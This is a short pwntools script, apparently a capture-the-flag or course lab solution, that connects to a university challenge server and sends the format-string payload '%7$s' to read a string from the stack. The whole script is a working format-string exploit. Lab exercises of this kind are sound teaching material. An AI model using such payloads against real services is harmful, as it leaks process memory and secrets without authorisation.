from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25192

s = remote(SERVER, PORT, timeout=9999)

payload = b"%7$s" # Read string from the 7th argument on the stack
s.sendline(payload)

r = s.recvline()
print(r.decode())